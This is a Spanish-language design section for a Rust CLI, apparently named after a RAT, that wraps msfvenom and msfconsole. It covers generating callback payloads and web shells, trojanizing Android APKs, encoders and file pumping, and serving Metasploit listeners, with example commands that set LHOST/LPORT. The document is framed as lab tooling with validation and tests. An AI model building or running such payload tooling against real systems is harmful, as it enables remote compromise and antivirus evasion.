Revisando el repositorio para alinear la sección con convenciones existentes.

## Sección técnica: adapter msfvenom, listeners y CLI

### 1. Adapter `msfvenom` (`spec.rs` → `msfvenom.rs`)

**Contrato.** `PayloadSpec` es el único tipo que cruza CLI/MCP/tests: campos cerrados (enums/allowlist), sin `extra_args` ni cadenas libres para payload/arch/formato.

```rust
// Campos conceptuales (enums cerrados en spec.rs)
struct PayloadSpec {
    route: RouteId,           // fila P1, no string msf
    lhost: IpAddr,            // o Hostname validado RFC 1123
    lport: u16,               // 1..=65535
    encoder: Option<Encoder>, // único opcional; sin pipelines legacy
    output: OutputRef,        // path bajo workspace/output
}
```

**Flujo.** `PayloadSpec::validate()` → `MsfvenomAdapter::to_argv(&spec) -> Vec<OsString>` → `Command::new("msfvenom").args(&argv)` con `env_clear()`, `current_dir` en tempdir del run, timeout configurable. Resolución de binario: ruta absoluta desde `doctor` / `tools.toml` (no confiar en PATH sin pin). Rechazo en frontera: `\r`, `\n`, `\0`, valores que empiecen por `-`.

**Mapeo a argv (plantilla, sin listar payloads concretos).** Orden fijo: flags de selección (`-p`, `-a`, `-f` según ruta) → variables (`LHOST=…`, `LPORT=…` vía `-e` solo donde el formato lo exija) → encoder único (`-e <Encoder>` si `Some`) → `-o <output>`. `--dry-run` imprime el argv serializable (JSON) sin ejecutar.

| Ruta P1 (`RouteId`) | Arch | Formato salida | Notas adapter |
|---|---|---|---|
| `windows_x64_exe` | x64 | exe | Post: magic MZ |
| `linux_elf` | x64/x86 según enum | elf | Post: magic ELF |
| `android_apk_raw` | dalvik/android | raw/apk según enum | Delega verificación a `apk` si aplica |
| `osx_macho` | x64/aarch64 | macho | Post: mach-o header |
| `web_php` / `web_jsp` / `web_war` | según tabla cerrada | php/jsp/war | Post: ZIP en war; texto no vacío en php/jsp |
| `cmd_sh` / `cmd_pl` / `cmd_py` | n/a | script format | Sin ejecución; solo generación en lab |

**Encoders.** Solo un `Encoder` opcional por spec. Cadenas tipo “×N shikata” del legacy **no** se modelan: si el usuario pide pipeline, error `UnsupportedEncoderPipeline` con hint de usar un solo encoder o ninguno.

**Post-condiciones.** Tras `status.success()`: existe archivo, `len > 0`, `verify_magic(route, path)` (MZ / ELF / ZIP u otro según ruta). Fallo → error con tail de stderr; artefacto no se renombra a `output/` final.

---

### 2. Listeners (`listener.rs` + `templates/*.rc.j2`)

**Generación.** `ListenerSpec { payload, lhost, lport, exit_on_session: false }` → render `minijinja` con escapado estricto (mismas reglas anti `\n`/`!` que en `agy-seguridad`). Plantilla mínima: `use exploit/multi/handler`, `set payload <…>`, `set LHOST/LPORT`, `set ExitOnSession false`, `run -j` solo si el flujo CLI lo documenta como batch; por defecto `run -z` / bloque no interactivo según convención Metasploit acordada en tests de snapshot.

**Ejecución.** `thetustrat listen` (no MCP por defecto en modo agente remoto):  
`Command::new(msfconsole_bin).args(["-q", "-r", rc_path])` — sin TTY, sin shell interactiva. Timeout de proceso + kill de grupo. Logs: stderr del hijo reenviado a stderr del padre con prefijo `[msfconsole]`; stdout ignorado salvo modo verbose.

**Salida.** `--dry-run`: solo escribe `.rc` y muestra ruta. Éxito operativo = proceso arrancó y superó preflight del RC (tests con stub `msfconsole` que valida argv y contenido del RC sin red).

---

### 3. CLI `clap` (árbol final)

```
thetustrat
├── payload    # genera vía msfvenom (rutas P1)
├── apk        # carrier Android (apktool / flutter); usa spec compartido
├── listen     # render .rc + opcional msfconsole -r
├── console    # utilidades msf (listados allowlist, sin shell arbitraria)
├── doctor     # checks + --fix con toolchain SHA256
├── config     # get/set paths, timeout default, output dir
├── pump       # pumper Rust puro
├── clean      # tempdirs / caché de runs
└── mcp        # feature rmcp, stdio (subcomando oculto si feature off)
```

**Flags globales** (en `thetustrat` y heredados donde aplique):  
`--json`, `--dry-run`, `--output <path>`, `--timeout <dur>` (ej. `120s`), `-v`/`--verbose`.

**Ejemplos no interactivos (ilustrativos):**

```bash
thetustrat --dry-run --json payload --route windows_x64_exe --lhost 10.0.0.5 --lport 4444 -o out/s.exe
thetustrat payload --route linux_elf --lhost 192.0.2.1 --lport 4433 --encoder shikata_ga_nai -o out/a.elf
thetustrat listen --lhost 10.0.0.5 --lport 4444 --payload <allowlist> --dry-run -o handler.rc
thetustrat doctor --json
thetustrat config set default-timeout 300s
```

`apk`, `pump`, `mcp` comparten `--json`, `--dry-run`, `--timeout`; `payload`/`apk` exigen `-o` o `--output`.

---

### 4. Errores típicos msfvenom → errores accionables (`thiserror`)

| Síntoma (stderr/heurística) | Variante Rust | Acción sugerida al usuario/agente |
|---|---|---|
| “invalid payload” / “unknown payload” | `InvalidPayload` | `thetustrat console list-payloads --route <id>`; corregir enum, no string libre |
| “no platform was selected” / arch mismatch | `ArchFormatMismatch` | Revisar fila P1: `--route` fija arch+formato; no mezclar manualmente |
| “incompatible arch” / “invalid arch” | `UnsupportedArchForRoute` | Cambiar `RouteId` o arquitectura permitida en tabla |
| “can't find version” / opción desconocida | `MsfvenomCliDrift` | `doctor` — versión Metasploit bajo mínimo pineado en `tools.toml` |
| proceso > timeout / sin salida | `Timeout` | Subir `--timeout`; comprobar carga CPU; evitar encoders en CI stub |
| éxito pero archivo vacío / sin magic | `ArtifactRejected` | No usar salida; leer stderr completo; reintentar sin encoder |
| binario no encontrado | `ToolNotFound` | `doctor --fix` o `config set msfvenom-path …` |
| fallo spawn / permisos | `SpawnFailed` | Permisos en tempdir; SELinux/AppArmor en lab |

Cada error implementa `source()`, `command_line()` (argv redactando paths sensibles) y `stderr_tail(n)` para MCP/JSON.

---

**Tests.** `MsfvenomAdapter::to_argv` con casos tabla P1 (golden argv). Integración con binario stub que comprueba args y escribe bytes MZ/ELF fake. `listener`: snapshot del RC renderizado. Sin E2E Metasploit en `cargo test` por defecto.
